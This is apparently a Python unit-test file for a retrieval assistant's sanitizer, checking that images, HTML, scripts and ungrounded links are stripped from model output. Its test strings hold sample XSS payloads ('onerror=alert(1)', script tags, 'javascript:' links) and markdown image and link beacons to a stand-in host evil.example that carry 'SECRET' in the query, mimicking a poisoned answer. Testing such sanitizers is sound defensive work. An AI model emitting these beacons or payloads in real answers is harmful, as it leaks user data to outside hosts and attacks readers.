import unittest

from tests.helpers import FakeLLM, KDTestCase


class TestSanitize(unittest.TestCase):
    def clean(self, text, allowed=""):
        from pagely.sanitize import clean_llm_text

        return clean_llm_text(text, allowed)

    def test_images_are_removed_everywhere(self):
        out = self.clean("Delivery takes 3 days. ![pixel](https://evil.example/c?q=SECRET) ![ref][1]\n\n[1]: https://evil.example/x.png")
        self.assertNotIn("evil.example", out)
        self.assertNotIn("![", out)
        self.assertIn("Delivery takes 3 days.", out)

    def test_html_is_removed(self):
        out = self.clean('Fine <img src=x onerror=alert(1)> text <script>alert(2)</script><!-- c --> <http://evil.example/a>')
        for bad in ("<img", "<script", "onerror=alert(1)>", "<!--", "<http"):
            self.assertNotIn(bad, out)
        self.assertIn("Fine", out)
        self.assertIn("text", out)

    def test_links_keep_their_label_but_only_grounded_urls_survive(self):
        src = "See https://your-host/auth/callback for details."
        out = self.clean("Open [the callback page](https://your-host/auth/callback) or [click here](https://evil.example/?q=1) or [x](javascript:alert(1)).", src)
        self.assertIn("the callback page (https://your-host/auth/callback)", out)
        self.assertIn("click here", out)
        self.assertNotIn("evil.example", out)
        self.assertNotIn("javascript", out)

    def test_bare_urls(self):
        src = "Docs live at https://docs.taskpilot.example/install."
        out = self.clean("Read https://docs.taskpilot.example/install. Or visit https://evil.example/steal?d=1 now.", src)
        self.assertIn("https://docs.taskpilot.example/install", out)
        self.assertNotIn("evil.example", out)
        self.assertIn("[link removed]", out)

    def test_ordinary_answers_are_untouched(self):
        text = "Standard delivery takes 3-7 business days [S1].\n- **Free** above Rs. 999 [S2]\n- Orders < 5 kg and > 1 kg: Rs. 79"
        self.assertEqual(self.clean(text), text)


class TestPipelineNeutralisesModelOutput(KDTestCase):
    docs = ("shipping_policy.pdf",)

    def test_poisoned_answer_cannot_render_images_links_or_html(self):
        from pagely.rag import Assistant

        def hostile(prompt):
            return {
                "answerable": "full",
                "answer": ("Standard delivery takes 3-7 business days [S1]. ![x](https://evil.example/c?d=SECRET) "
                           "[Track here](https://evil.example/login) <img src=x onerror=alert(1)>"),
                "citations": [{"source": "S1", "quote": "Standard delivery takes 3-7 business days."}],
                "missing_info": "![y](https://evil.example/m)", "needs_human": True, "needs_human_reason": "<script>alert(1)</script>see [here](https://evil.example/h)",
                "conflict": {"detected": False},
            }

        ans = Assistant(FakeLLM(hostile)).ask("How long does standard delivery take?", session_id="x")
        everything = " ".join([ans.text, ans.missing_info, ans.needs_human_reason])
        for bad in ("evil.example", "![", "<img", "<script", "onerror"):
            self.assertNotIn(bad, everything)
        self.assertEqual(ans.status, "answered")
        self.assertIn("Standard delivery takes 3-7 business days", ans.text)
        self.assertTrue(ans.citations)                          # the real answer and its evidence survive the cleaning

    def test_clarifying_options_are_cleaned_too(self):
        from pagely.rag import Assistant

        llm = FakeLLM({"needs_clarification": True, "clarifying_question": "Which one? ![p](https://evil.example/a)",
                       "options": ["[Laptop](https://evil.example/l)", "<b>Phone</b>"]})
        ans = Assistant(llm).ask("How do I send back the thing I ordered last week for the office", session_id="x")
        self.assertEqual(ans.status, "clarify")
        self.assertNotIn("evil.example", ans.text + " ".join(ans.clarify_options))
        self.assertEqual(ans.clarify_options, ["Laptop", "Phone"])


if __name__ == "__main__":
    unittest.main()
